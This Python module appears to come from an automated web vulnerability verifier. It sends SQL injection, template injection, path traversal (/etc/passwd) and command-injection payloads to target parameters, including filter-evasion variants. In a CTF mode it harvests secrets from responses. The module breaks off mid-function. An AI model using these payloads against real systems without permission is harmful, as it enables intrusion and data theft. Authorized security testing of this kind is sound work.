#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""双档深层验证调度器：safe_proof（默认无害）与 ctf_extract（夺旗）。"""
from __future__ import annotations

import base64
import hashlib
import html
import json
import os
import re
import time
import urllib.parse

try:
    from . import auth, authz_queue, contracts, ctf_extract, l2_primitives, state
except ImportError:
    import auth
    import authz_queue
    import contracts
    import ctf_extract
    import l2_primitives
    import state

import evidence_assert  # noqa: E402

DEEP_VERIFY_MODES = ("safe_proof", "ctf_extract")
SUPPORTED_ATTACKS = frozenset({"sqli", "ssti", "lfi", "path_traversal", "ssrf", "cmdi", "xxe", "type_confusion"})

_SSTI_ARITH_PAIRS = (
    ("parallax (17*23)", "parallax {{17*23}}", "parallax {{19*29}}", "391", "551", "jinja_curly"),
    ("parallax (17*23)", "parallax ${17*23}", "parallax ${19*29}", "391", "551", "el_dollar"),
    ("parallax (17*23)", "parallax #{17*23}", "parallax #{19*29}", "391", "551", "ruby_hash"),
    ("parallax (17*23)", "parallax <%= 17*23 %>", "parallax <%= 19*29 %>", "391", "551", "erb_tag"),
)
_LFI_SAFE_PAYLOADS = (
    "../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd", "....//....//....//....//etc/passwd", "/etc/passwd",
)
_SQLI_DIFF_PAIRS = (
    ("' OR '1'='1", "' AND '1'='2"), ('" OR "1"="1', '" AND "1"="2'),
    ("' OR 1=1-- -", "' AND 1=2-- -"), ('" OR 1=1-- -', '" AND 1=2-- -'),
    ("' OR 1=1#", "' AND 1=2#"), ('" OR 1=1#', '" AND 1=2#'),
    ("admin' OR '1'='1'-- -", "admin' AND '1'='2'-- -"), ("1 OR 1=1", "1 AND 1=2"),
)
_SQLI_SECOND_ALGEBRAIC_PAIR = {
    "' OR '1'='1": ("' OR '2'='2", "' AND '2'='3"),
    '" OR "1"="1': ('" OR "2"="2', '" AND "2"="3'),
    "' OR 1=1-- -": ("' OR 2=2-- -", "' AND 2=3-- -"),
    '" OR 1=1-- -': ('" OR 2=2-- -', '" AND 2=3-- -'),
    "' OR 1=1#": ("' OR 2=2#", "' AND 2=3#"),
    '" OR 1=1#': ('" OR 2=2#', '" AND 2=3#'),
    "admin' OR '1'='1'-- -": ("admin' OR '2'='2'-- -", "admin' AND '2'='3'-- -"),
    "1 OR 1=1": ("1 OR 2=2", "1 AND 2=3"),
}
_SQLI_SAFE_META_PROBES = (
    ("' UNION SELECT ('parallax_sqli_' || (17*23))-- -", "parallax_sqli_391"),
    ("' UNION SELECT CONCAT('parallax_sqli_', 17*23)-- -", "parallax_sqli_391"),
    ("' UNION SELECT version()-- -", ""),
)
_SQLI_TIME_PROBES = (("' OR SLEEP(2)-- -", "' OR SLEEP(0)-- -"), ("' || pg_sleep(2)-- -", "' || pg_sleep(0)-- -"))
_B64_CHUNK_RE = re.compile(r"\b[A-Za-z0-9+/]{16,4096}={0,2}\b")
_PARAM_HINT_RE = re.compile(r"(?:missing(?: required)?(?: query| body)? param(?:eter)?|parameter)\s*[:=]?\s*['\"]?([A-Za-z0-9_.-]{1,40})['\"]?", re.I)
_JSON_PARSE_ERR_RE = re.compile(
    r"(?:json(?:decode)?error|failed to decode json|json parse error|invalid json|"
    r"expecting value|unexpected token|malformed json|request body.*json)", re.I,
)
_SQLI_ERROR_RE = re.compile(
    r"(?:you have an error in your sql syntax|warning:\s*mysqli?_|unclosed quotation mark|"
    r"ora-\d{5}|sqlite_error|sqlite3?\.\w*error|postgresql.*error|pg_query|sqlstate\[|"
    r"same number of result columns|selects to the left and right|unknown column|"
    r"no such column|no such table|unterminated quoted string|syntax error near|near\s+[\"'])", re.I,
)
_CMDI_MARKER = "398752"
_CMDI_SAFE_TEMPLATES = (
    (";", "expr 17 \\* 23456"), ("|", "expr 17 \\* 23456"), ("\n", "expr 17 \\* 23456"),
    (";", "expr${IFS}17${IFS}\\*${IFS}23456"), ("|", "expr${IFS}17${IFS}\\*${IFS}23456"),
)
_CMDI_FILTER_HINT_RE = re.compile(r"(?:blocked|forbidden|filtered|waf|not allowed|command not allowed|illegal|hack|attack|malicious|rejected|disallowed|denied)", re.I)
_XXE_INTERNAL_MARKER = "PARALLAXEINTERNAL77"
_XML_TAG_NAME_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_.-]{0,48}$")
_NOSQL_ERR_RE = re.compile(r"(?:unknown\s+operator|bad\s+value|invalid\s+operator|\$parallaxInvalidOp|cast\s+to\s+string\s+failed|mongoerror|mongodb|mongoose|bson|cannot\s+use\s+operator)", re.I)
_PARAM_DEFAULTS = {
    "sqli": ["q", "id", "search", "query", "username"],
    "ssti": ["name", "tpl", "template", "text", "preview"],
    "lfi": ["file", "path", "name", "page", "template"],
    "path_traversal": ["file", "path", "name", "filename", "doc"],
    "ssrf": ["url", "target", "callback", "webhook", "uri"],
    "cmdi": ["cmd", "command", "host", "ip", "target"],
}

_sql_metadata_candidates = ctf_extract.sql_metadata_candidates
_same_origin_l0_script_targets = ctf_extract.same_origin_l0_script_targets


def nosql_verify_enabled() -> bool:
    return os.environ.get("FX_NOSQL_VERIFY", "1").strip() != "0"


def second_order_verify_enabled() -> bool:
    return os.environ.get("FX_SECOND_ORDER_VERIFY", "1").strip() != "0"


def deep_verify_enabled() -> bool:
    return os.environ.get("FX_DEEP_VERIFY", "1").strip() != "0"


def resolve_verify_mode(profile: str | None) -> str:
    return "ctf_extract" if (isinstance(profile, str) and profile.strip().lower() == "ctf") else "safe_proof"


def ctf_continue_on_safe_t3() -> bool:
    return os.environ.get("FX_CTF_CONTINUE_ON_SAFE_T3", "1").strip() != "0"


def strict_contract_params_enabled() -> bool:
    return os.environ.get("FX_DV_STRICT_CONTRACT_PARAMS", "1").strip() != "0"


def _is_goal_satisfied(finding, mode: str) -> bool:
    if not isinstance(finding, dict):
        return False
    return True if (mode != "ctf_extract" or not ctf_continue_on_safe_t3()) else (finding.get("ctf_flag_matched") is True)


def _strict_readonly_active(rundir: str | None) -> bool:
    if not rundir:
        return False
    try:
        meta = state.read(rundir, "meta")
        return bool(isinstance(meta, dict) and isinstance(meta.get("config"), dict) and meta["config"].get("strict_readonly") is True)
    except Exception:                                             # noqa: BLE001
        return False


def _resolve_second_order_readback_urls(task: dict, endpoint: str, write_probe: dict | None, runtime: dict) -> list[str]:
    if not second_order_verify_enabled() or not isinstance(task, dict):
        return []
    if str(task.get("method") or "GET").strip().upper() not in ("POST", "PUT", "PATCH"):
        return []
    rundir = runtime.get("rundir") if isinstance(runtime, dict) else None
    norm_origin = contracts.url_origin(endpoint)
    if _strict_readonly_active(rundir) or not norm_origin:
        return []
    cands: list[str] = []
    if isinstance(write_probe, dict):
        wp_resp = write_probe.get("resp")
        wp_hdrs = dict(getattr(wp_resp, "headers", None) or {}) if wp_resp is not None else {}
        try:
            cands.extend(u.strip() for u in l2_primitives.extract_response_readback_urls(endpoint, status=write_probe.get("status"), headers=wp_hdrs, body=str(write_probe.get("body") or "")) if isinstance(u, str) and u.strip())
        except Exception:                                         # noqa: BLE001
            pass
    try:
        explicit_rb, _ = contracts.resolve_explicit_readback_urls(task, endpoint)
        cands.extend(u.strip() for u in (explicit_rb or ()) if isinstance(u, str) and u.strip())
    except Exception:                                             # noqa: BLE001
        pass
    try:
        if isinstance(inferred := l2_primitives._infer_readback_url(task, endpoint), str) and inferred.strip():
            cands.append(inferred.strip())
    except Exception:                                             # noqa: BLE001
        pass
    return list(dict.fromkeys(u for u in cands if u.startswith(("http://", "https://")) and contracts.url_origin(u) == norm_origin))[:2]


def _send_readback_get(req_fn, audit_fn, rundir: str | None, task: dict, rb_url: str, *, source: str, phase: str, paired_write: dict | None = None) -> dict | None:
    try:
        resp = req_fn("GET", rb_url, timeout=8, allow_redirects=True)
    except Exception:                                             # noqa: BLE001
        return None
    if resp is None:
        return None
    status, body = getattr(resp, "status_code", None), getattr(resp, "text", None) or ""
    ctype = l2_primitives._lower_headers(getattr(resp, "headers", None)).get("content-type", "")
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    ref, ln, lp = audit_fn(rundir, method="GET", url=rb_url, request_body="", status=status, body=body, identity=actor_id, source=source, extra={"phase": phase})
    req_args: dict = {"method": "GET", "url": rb_url}
    if isinstance(paired_write, dict):
        if isinstance(paired_write.get("req_args"), dict):
            pw_args = dict(paired_write["req_args"])
            req_args["paired_write"] = pw_args
            for bk in ("data", "json", "body", "form"):
                if bk in pw_args and pw_args[bk] is not None:
                    req_args[bk] = pw_args[bk]
                    break
        if paired_write.get("value"):
            req_args["stored_payload"] = str(paired_write["value"])
    return {
        "resp": resp, "status": status, "body": body, "content_type": ctype,
        "url": rb_url, "method": "GET", "req_body": "",
        "req_args_json": json.dumps(req_args, ensure_ascii=False), "req_args": req_args,
        "actor_id": actor_id, "ref": ref or "", "line": ln, "log_path": lp or "",
    }


def _sibling_default_value(field_name: str, form_defaults) -> str:
    if isinstance(form_defaults, dict) and isinstance(val := form_defaults.get(field_name), str) and val.strip():
        return val.strip()[:64]
    low = str(field_name or "").strip().lower()
    if any(k in low for k in ("pass", "passwd", "pwd", "secret")):
        return "parallax_pass_123"
    if any(k in low for k in ("user", "login", "email", "account")):
        return "parallax_user"
    return "Submit" if any(k in low for k in ("submit", "button", "action", "go")) else "1"


def _write_encoding_first(task: dict) -> str:
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").strip().lower()
    if "json" in ct:
        return "json"
    if ct and ("form" in ct or "multipart" in ct):
        return "form"
    return "json" if (rc.get("json_like") is True and not (rc.get("form_page") or task.get("form_page"))) else "form"


def _write_probe_payload(task: dict, param: str, value: str) -> tuple[dict, list[str], dict]:
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    body_params = contracts.sanitize_param_names(rc.get("body_params") or ()) or (contracts.sanitize_param_names(list(form_defaults.keys())) if form_defaults else [])
    if contracts.structured_mutation_enabled():
        structured, _ = contracts.build_structured_write_payload(rc, param, value)
        if structured is not None:
            return structured, body_params, form_defaults
    use_json_types = bool(param_types and _write_encoding_first(task) == "json")
    payload = {
        other: (
            contracts.typed_default_value(other, param_types=param_types, form_defaults=form_defaults, as_json=True, fallback=_sibling_default_value(other, form_defaults))
            if (use_json_types and other in param_types)
            else _sibling_default_value(other, form_defaults)
        )
        for other in body_params if other != param and other not in file_fields
    }
    payload[param] = value
    return payload, body_params, form_defaults


def _looks_like_json_parse_error(resp) -> bool:
    st = getattr(resp, "status_code", None)
    return True if st == 415 else (bool(_JSON_PARSE_ERR_RE.search(str(getattr(resp, "text", None) or ""))) if st in (400, 422) else False)


def write_probe_allowed(task: dict | None, mode: str, *, allow_probe: bool | None = None, rundir: str | None = None) -> tuple[bool, str]:
    t = task if isinstance(task, dict) else {}
    req_method = str(t.get("method") or "GET").strip().upper()
    if req_method not in ("GET", "HEAD", "OPTIONS") and _strict_readonly_active(rundir):
        return False, "strict_readonly"
    atk = str(t.get("attack") or "").strip().lower()
    eff_allow = l2_primitives.resolve_state_probe_allowed(allow_probe)
    if atk == "state_change":
        err, _ = l2_primitives.state_change_write_gate_error(t, allow_probe=eff_allow)
        if err:
            return False, str(err)
        return (False, "state_change_probe_disabled") if (mode != "ctf_extract" and not eff_allow) else (True, "ok")
    if t.get("requires_state_mutation") is True or req_method in ("PUT", "DELETE", "PATCH"):
        if not eff_allow:
            return False, "state_change_probe_disabled"
        if t.get("allow_state_mutation") is not True:
            return False, "state_change_write_unauthorized"
    return True, "ok"


def _candidate_params(task: dict, attack: str, rundir: str | None) -> tuple[list[str], list[str]]:
    endpoint = str(task.get("endpoint") or "")
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    info = l2_primitives.collect_task_param_candidates(task, endpoint, rundir)
    defaults = _PARAM_DEFAULTS.get(attack, ["q", "id"])
    cp_raw = task.get("_confirmed_param")
    confirmed_p = contracts.sanitize_param_names([cp_raw] if isinstance(cp_raw, str) and cp_raw else ())
    file_fields = info["file_fields"]
    if strict_contract_params_enabled():
        sf = [p for p in info["focus"] if p not in file_fields]
        sl = [p for p in info["ordered_leaf"] if p not in file_fields]
        sb = [p for p in info["raw_rc_b"] if p not in file_fields]
        explicit_q = list(dict.fromkeys(confirmed_p + info["focus"] + info["wm_params"] + info["need"] + info["q_names"] + info["raw_rc_q"] + info["path_names"]))
        explicit_b = list(dict.fromkeys(confirmed_p + sf + info["wm_params"] + info["need"] + sl + sb))
        is_pure_upload = bool((file_fields or rc.get("has_file_input") is True) and not explicit_b)
        q_cands = explicit_q if explicit_q else list(defaults)
        b_cands = explicit_b if explicit_b else ([] if is_pure_upload else list(defaults))
    else:
        q_cands = list(dict.fromkeys(confirmed_p + info["focus"] + info["wm_params"] + info["need"] + info["q_names"] + info["raw_rc_q"] + info["path_names"] + defaults))
        b_cands = list(dict.fromkeys(confirmed_p + info["focus"] + info["wm_params"] + info["need"] + info["ordered_leaf"] + info["raw_rc_b"] + defaults))
    return q_cands[:8], b_cands[:8]


def _decode_b64_printable_chunks(body_text: str, *, limit: int = 8) -> list[str]:
    if not isinstance(body_text, str) or len(body_text) < 16:
        return []
    decoded, seen = [], set()
    for idx, m in enumerate(_B64_CHUNK_RE.finditer(body_text)):
        if idx >= limit:
            break
        tok = m.group(0)
        pad = (-len(tok)) % 4
        if tok in seen or pad == 3:
            continue
        seen.add(tok)
        try:
            raw = base64.b64decode(tok + ("=" * pad), validate=False)
        except Exception:                                         # noqa: BLE001
            continue
        txt = raw.decode("utf-8", "ignore").strip() if raw else ""
        if txt and sum(1 for ch in txt if ch.isprintable() or ch in "\r\n\t") / max(1, len(txt)) >= 0.8:
            decoded.append(txt)
    return decoded


def _safe_update_wm(rundir: str | None, task: dict | None, patch: dict) -> None:
    if rundir and isinstance(task, dict) and (rid := state.root_task_id_of(task)):
        try:
            state.update_task_working_memory(rundir, rid, patch)
        except Exception:                                         # noqa: BLE001
            pass


def _update_wm_clues(rundir: str | None, task: dict, *, params=(), body_text: str = "", mode: str = "safe_proof") -> list[str]:
    if not rundir or not isinstance(task, dict) or not state.root_task_id_of(task):
        return []
    found_params = list(dict.fromkeys(str(p).strip() for p in (params or ()) if isinstance(p, str) and str(p).strip()))
    found_paths: list[str] = []
    recorded_secrets = set()
    is_ctf = (mode == "ctf_extract")
    texts = ([body_text] + (_decode_b64_printable_chunks(body_text) if is_ctf else [])) if (isinstance(body_text, str) and body_text) else []
    origin = contracts.url_origin(str(task.get("endpoint") or ""))
    if texts and origin:
        try:
            import artifact_ingest as _aing
            if _aing.artifact_ingest_enabled():
                ing_res = _aing.ingest_leaked_artifact(
                    body_text, source_url=str(task.get("endpoint") or ""), target_origin=origin,
                    rundir=rundir, source_task_id=str(task.get("task_id") or ""), decode_base64=is_ctf,
                )
                if is_ctf:
                    for p in (ing_res.get("observed_params") or ()):
                        if (ps := str(p or "").strip()) and ps not in found_params:
                            found_params.append(ps)
                for drec in (ing_res.get("derived_records") or ()):
                    _safe_update_wm(rundir, task, {"derived_artifacts": [drec]})
        except Exception:                                         # noqa: BLE001
            pass
    for txt in texts:
        for m in _PARAM_HINT_RE.finditer(txt):
            if (ps := str(m.group(1) or "").strip()) and ps not in found_params:
                found_params.append(ps)
        if not is_ctf:
            continue
        ctf_params, ctf_files, ctf_secrets = ctf_extract.extract_ctf_text_clues(txt)
        for cp in ctf_params:
            if (ps := str(cp or "").strip()) and ps not in found_params:
                found_params.append(ps)
        for p in ctf_files:
            if (norm := str(p or "").strip().replace("\\", "/")) and norm not in found_paths:
                found_paths.append(norm)
                if len(found_paths) >= 12:
                    break
        for name, val in ctf_secrets:
            if (name, val) in recorded_secrets:
                continue
            recorded_secrets.add((name, val))
            try:
                rec = state.record_derived_artifact(
                    rundir,
                    {
                        "kind": state.classify_derived_artifact_kind(name, val) or "secret",
                        "name": name[:80], "value": val, "origin": origin,
                        "source_task_id": str(task.get("task_id") or ""),
                    },
                    target_origin=origin,
                )
                _safe_update_wm(rundir, task, {"derived_artifacts": [rec]})
            except Exception:                                     # noqa: BLE001
                pass
    patch: dict = {"profile": "ctf" if is_ctf else "blackbox"}
    if found_params:
        patch["known_params"] = found_params
    if found_paths:
        patch["known_paths"] = found_paths[:12]
    _safe_update_wm(rundir, task, patch)
    return found_paths


def _wm_clues_signature(rundir: str | None, task: dict | None) -> str:
    if not rundir or not isinstance(task, dict) or not (rid := state.root_task_id_of(task)):
        return ""
    try:
        wm = state.get_task_working_memory(rundir, rid)
    except Exception:                                             # noqa: BLE001
        return ""
    if not isinstance(wm, dict):
        return ""
    kp = sorted(str(x) for x in (wm.get("known_params") or ()) if isinstance(x, str) and x)
    kpath = sorted(str(x) for x in (wm.get("known_paths") or ()) if isinstance(x, str) and x)
    return hashlib.sha1((("|".join(kp)) + "::" + ("|".join(kpath))).encode("utf-8", "replace")).hexdigest()[:16] if (kp or kpath) else ""


def _record_dv_history(rundir: str | None, task: dict, *, kind: str, mode: str, outcome: str, reason: str, evidence_refs: list[str] | None = None) -> None:
    _safe_update_wm(
        rundir, task,
        {
            "endpoint": str((task or {}).get("endpoint") or ""),
            "method": str((task or {}).get("method") or "GET").upper(),
            "attack": str((task or {}).get("attack") or "").lower(),
            "profile": "ctf" if mode == "ctf_extract" else "blackbox",
            "deep_verify_history": [{
                "kind": str(kind or ""), "mode": str(mode or "safe_proof"),
                "outcome": str(outcome or ""), "reason": str(reason or "unknown"),
                "clues_sig": _wm_clues_signature(rundir, task),
                "evidence_refs": list(evidence_refs or ()),
            }],
        },
    )


def _send_probe(req_fn, audit_fn, rundir, task, *, method: str, endpoint: str, param: str, value: str, source: str, phase: str):
    return l2_primitives.send_contract_param_probe(
        req_fn, audit_fn, rundir, task,
        method=method, endpoint=endpoint, param=param, value=value, source=source, phase=phase,
        payload_fn=lambda t, p, v: _write_probe_payload(t, p, v)[0],
        first_enc_fn=_write_encoding_first,
        json_err_fn=_looks_like_json_parse_error,
        wm_feedback_fn=lambda tag: _safe_update_wm(rundir, task, {"filtered_chars": [tag]}),
    )


def _commit_t3_finding(task: dict, *, attack: str, mode: str, endpoint: str, method: str, verdict: dict, title: str, probe: dict, ev_refs: list[str], pending_attempts: list[dict], attempts_out: list[dict] | None, rundir: str | None, source_tag: str) -> dict | None:
    verdict = l2_primitives._pin_task_resource(verdict, endpoint)
    reason, body = str(verdict.get("reason") or ""), str(probe.get("body") or "")
    if pending_attempts:
        v_fields = l2_primitives._verdict_attempt_fields(verdict)
        for att in ([a for a in pending_attempts if isinstance(a, dict) and a.get("matched")] or [pending_attempts[-1]]):
            if isinstance(att, dict):
                att.update(v_fields)
    finding = l2_primitives._commit_confirmed_finding(
        task, pending_attempts, attempts_out,
        attack=attack, endpoint=endpoint, method=method, title=title, model_evidence=body[:600],
        request=dict(probe.get("req_args") or {"method": method, "url": endpoint}),
        response_short=body[:200], evidence_ref=ev_refs[0] if ev_refs else (probe.get("ref") or ""),
        evidence_refs=list(dict.fromkeys(r for r in ev_refs if r)),
        source=f"harness:deep_verify:{source_tag}", reason=reason, verdict=verdict,
        extra_fields={"deep_verify_mode": mode, "missing": []},
    )
    if finding is not None:
        _record_dv_history(rundir, task, kind=attack, mode=mode, outcome="confirmed", reason=reason, evidence_refs=finding.get("evidence_refs") or [])
    return finding


def _assess_and_commit(task: dict, runtime: dict, *, attack: str, assert_kind: str | None = None, mode: str, endpoint: str, method: str, probe: dict, probes_for_attempts=None, ev_refs: list[str] | None = None, differential: dict | None = None, extra_ctx: dict | None = None, eval_body: str | None = None, commit_body: str | None = None, resp_headers_json: str = "", title, source_tag: str, param: str | None = None, attempts_out: list[dict] | None = None) -> tuple[dict | None, str]:
    rundir = runtime.get("rundir")
    ctx = l2_primitives._build_ctx(
        task, actor_id=probe["actor_id"], req_method=method, req_url=probe["url"],
        req_body=probe["req_body"] or "", resp=probe["resp"],
        differential=differential, runtime=runtime, extra=extra_ctx,
    )
    verdict = evidence_assert.assess_evidence(
        assert_kind or attack, (probe["body"] if eval_body is None else eval_body),
        probe["req_args_json"], probe["status"], resp_headers_json, context=ctx,
    )
    reason = str(verdict.get("reason") or "")
    if not (verdict.get("passed") and verdict.get("supported")):
        return None, reason
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    refs = [r for r in (ev_refs if ev_refs is not None else [probe["ref"]]) if r]
    commit_probe = dict(probe, body=commit_body) if commit_body is not None else probe
    pending = []
    for e in (probes_for_attempts or (probe,)):
        is_hit = e is probe
        att = mk_att(task, e["method"], e["url"], e["req_body"], e["status"], (commit_probe["body"] if is_hit else e["body"]), is_hit, reason, source=f"deep_verify:{source_tag}")
        attach_att(att, ev_ref=(refs[0] if (is_hit and refs) else e["ref"]), ev_refs=(refs if is_hit else ([e["ref"]] if e["ref"] else None)), log_path=e["log_path"], audit_line=e["line"])
        pending.append(att)
    if param:
        _update_wm_clues(rundir, task, params=[param], mode=mode)
    finding = _commit_t3_finding(
        task, attack=attack, mode=mode, endpoint=endpoint, method=method, verdict=verdict,
        title=(title(reason) if callable(title) else str(title)), probe=commit_probe,
        ev_refs=refs, pending_attempts=pending, attempts_out=attempts_out,
        rundir=rundir, source_tag=source_tag,
    )
    return finding, reason


def _scrub_sqli_echo(body: str, payload: str) -> str:
    text, pl = str(body or ""), str(payload or "")
    for form in (pl, html.escape(pl, quote=True), html.escape(pl, quote=False), urllib.parse.quote(pl, safe=""), urllib.parse.quote_plus(pl)):
        if form:
            text = text.replace(form, " ")
    text = html.unescape(text)
    return text.replace(pl, " ") if pl else text


def _is_sqli_error_probe(probe: dict) -> bool:
    st = (probe or {}).get("status")
    return True if (isinstance(st, int) and st >= 400) else bool(_SQLI_ERROR_RE.search(str((probe or {}).get("body") or "")))


def _load_confirmed_vector(task: dict, rundir: str | None, *, expected_attack: str) -> dict:
    out: dict[str, str] = {}
    if rundir and isinstance(task, dict):
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict) and isinstance(wm_cv := wm.get("confirmed_vector"), dict):
                if not wm_cv.get("attack") or wm_cv.get("attack") == expected_attack:
                    out.update({k: v for k, v in wm_cv.items() if isinstance(v, str) and v})
        except Exception:                                         # noqa: BLE001
            pass
    if isinstance(task, dict) and isinstance(t_cv := task.get("_confirmed_vector"), dict):
        if not t_cv.get("attack") or t_cv.get("attack") == expected_attack:
            out.update({k: v for k, v in t_cv.items() if isinstance(v, str) and v})
    return out


def _record_confirmed_vector(rundir: str | None, task: dict, vec: dict) -> None:
    if not isinstance(task, dict) or not isinstance(vec, dict):
        return
    clean = {k: v for k, v in vec.items() if isinstance(v, str) and v}
    if not clean:
        return
    task["_confirmed_vector"] = dict(clean)
    if clean.get("param"):
        task["_confirmed_param"] = clean["param"]
    if clean.get("separator"):
        task["_confirmed_sep"] = clean["separator"]
    _safe_update_wm(rundir, task, {"confirmed_vector": clean, **({"known_params": [clean["param"]]} if clean.get("param") else {})})


def _infer_sqli_close_style(payload: str) -> tuple[str, str]:
    s = str(payload or "")
    pref = '"' if '"' in s and ("'" not in s or s.find('"') < s.find("'")) else ("'" if "'" in s else "1")
    suff = "-- -" if "--" in s else ("#" if "#" in s else "")
    return pref, suff


def format_sqli_close_hint(close_prefix, close_suffix="") -> str:
    if not isinstance(close_prefix, str) or not (pref := close_prefix.strip()):
        return ""
    suff = close_suffix.strip() if isinstance(close_suffix, str) else ""
    desc = (
        "单引号字符型(以 ' 闭合)" if pref == "'"
        else ('双引号字符型(以 " 闭合)' if pref == '"'
              else (f"数字型无引号(基准值 {pref}，勿加单/双引号闭合)" if pref.isdigit() else f"前缀 {pref}"))
    )
    return f"{desc}，注释后缀 {suff}" if suff else desc


def _ordered_verify_params(task: dict, attack: str, method: str, rundir: str | None, *, skip_safe: bool, cv_attack: str | None = None):
    q_cands, b_cands = _candidate_params(task, attack, rundir)
    params = list(q_cands if method in ("GET", "HEAD", "OPTIONS") else b_cands)
    prev_cv = _load_confirmed_vector(task, rundir, expected_attack=cv_attack) if cv_attack else {}
    confirmed_p = str(task.get("_confirmed_param") or prev_cv.get("param") or "").strip()
    if confirmed_p:
        if cv_attack:
            if confirmed_p in params:
                params.remove(confirmed_p)
            params.insert(0, confirmed_p)
            if skip_safe:
                params = [confirmed_p]
        elif skip_safe and confirmed_p in params:
            params = [confirmed_p]
    return params, prev_cv


def _verify_sqli(task: dict, runtime: dict, mode: str, *, attempts_out: list[dict] | None) -> dict | None:
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    skip_safe = bool(mode == "ctf_extract" and task.get("_skip_safe_proof") is True)
    params, _ = _ordered_verify_params(task, "sqli", method, rundir, skip_safe=skip_safe, cv_attack="sqli")
    last_reason, best_safe = "no_sqli_differential", None

    def _save_vec(param_s: str, sample: str, pr: dict) -> None:
        cpref, csuff = _infer_sqli_close_style(sample)
        _record_confirmed_vector(rundir, task, {
            "attack": "sqli", "param": str(param_s), "close_prefix": cpref,
            "close_suffix": csuff, "payload_sample": sample, "source_ref": str(pr.get("ref") or ""),
        })

    for param in params[:4]:
        base = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value="parallax_safe_1", source="deep_verify:sqli", phase="baseline")
        if base is None:
            continue
        _update_wm_clues(rundir, task, body_text=base["body"], mode=mode)
        title_fn = lambda r, _ep=endpoint, _p=param: f"SQL 注入深度验证确认：{_ep} 参数 {_p}（{r[:60]}）"

        if not skip_safe:
            for t_val, f_val in _SQLI_DIFF_PAIRS:
                inj = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=t_val, source="deep_verify:sqli", phase="injected")
                if inj is None:
                    continue
                ctrl = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=f_val, source="deep_verify:sqli", phase="control")
                diff_ctx = {
                    "param": param, "same_sibling_fields": True,
                    "baseline": {"status": base["status"], "body": base["body"], "value": "parallax_safe_1"},
                    "injected": {"status": inj["status"], "body": inj["body"], "value": t_val},
                    **({"control": {"status": ctrl["status"], "body": ctrl["body"], "value": f_val}} if ctrl is not None else {}),
                }
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=inj, probes_for_attempts=[base, inj] + ([ctrl] if ctrl is not None else []),
                    ev_refs=[inj["ref"], base["ref"], (ctrl or {}).get("ref")],
                    differential=diff_ctx, title=title_fn, source_tag="sqli", param=param, attempts_out=attempts_out,
                )
                if (
                    finding is None and ctrl is not None
                    and isinstance(inj.get("status"), int) and 200 <= inj["status"] < 300
                    and isinstance(ctrl.get("status"), int) and 200 <= ctrl["status"] < 300
                    and t_val in _SQLI_SECOND_ALGEBRAIC_PAIR
                ):
                    nt1, nf1 = evidence_assert._norm_bool_template(inj["body"], t_val), evidence_assert._norm_bool_template(ctrl["body"], f_val)
                    if (nt1 or nf1) and nt1 != nf1:
                        t2_val, f2_val = _SQLI_SECOND_ALGEBRAIC_PAIR[t_val]
                        inj2 = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=t2_val, source="deep_verify:sqli", phase="injected2")
                        ctrl2 = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=f2_val, source="deep_verify:sqli", phase="control2") if inj2 is not None else None
                        if inj2 is not None and ctrl2 is not None:
                            dual_ctx = dict(diff_ctx, injected2={"status": inj2["status"], "body": inj2["body"], "value": t2_val}, control2={"status": ctrl2["status"], "body": ctrl2["body"], "value": f2_val})
                            finding, reason = _assess_and_commit(
                                task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                                probe=inj, probes_for_attempts=[base, inj, ctrl, inj2, ctrl2],
                                ev_refs=[inj["ref"], ctrl["ref"], inj2["ref"], ctrl2["ref"], base["ref"]],
                                differential=dual_ctx, title=title_fn, source_tag="sqli_dual_bool", param=param, attempts_out=attempts_out,
                            )
                last_reason = reason or last_reason
                if finding is not None:
                    _save_vec(param, t_val, inj)
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding
                    break

        if not skip_safe and (best_safe is None or mode != "ctf_extract" or not ctf_continue_on_safe_t3()):
            for meta_pl, marker in _SQLI_SAFE_META_PROBES:
                m_probe = _send_probe(req_fn, audit_fn, rundir, task, method=method, endpoint=endpoint, param=param, value=meta_pl, source="deep_verify:sqli_meta", phase="safe_meta")
                if m_probe is None:
                    continue
                finding, reason = _assess_and_commit(
                    task, runtime, attack="sqli", mode=mode, endpoint=endpoint, method=method,
                    probe=m_probe, probes_for_attempts=(base, m_probe), ev_refs=[m_probe["ref"], base["ref"]],
                    differential={"marker": marker, "raw_input": f"{m_probe['url']} {meta_pl}", "baseline": {"status": base["status"], "body": base["body"]}, "injected": {"status": m_probe["status"], "body": m_probe["body"]}},
                    title=title_fn, source_tag="sqli_meta", param=param, attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    _save_vec(param, meta_pl, m_probe)
                    if _is_goal_satisfied(finding, mode):
                        return finding
                    best_safe = best_safe or finding
                    break

        time_env = os.environ.get("FX_SQLI_TIME_DIFF", "").strip()
        if not skip_safe and best_safe is None and time_env != "0" and (time_env == "1" or task.get("focus_escalation") is True):
            for t_pl, c_pl in _SQLI_TIME_PROBES:
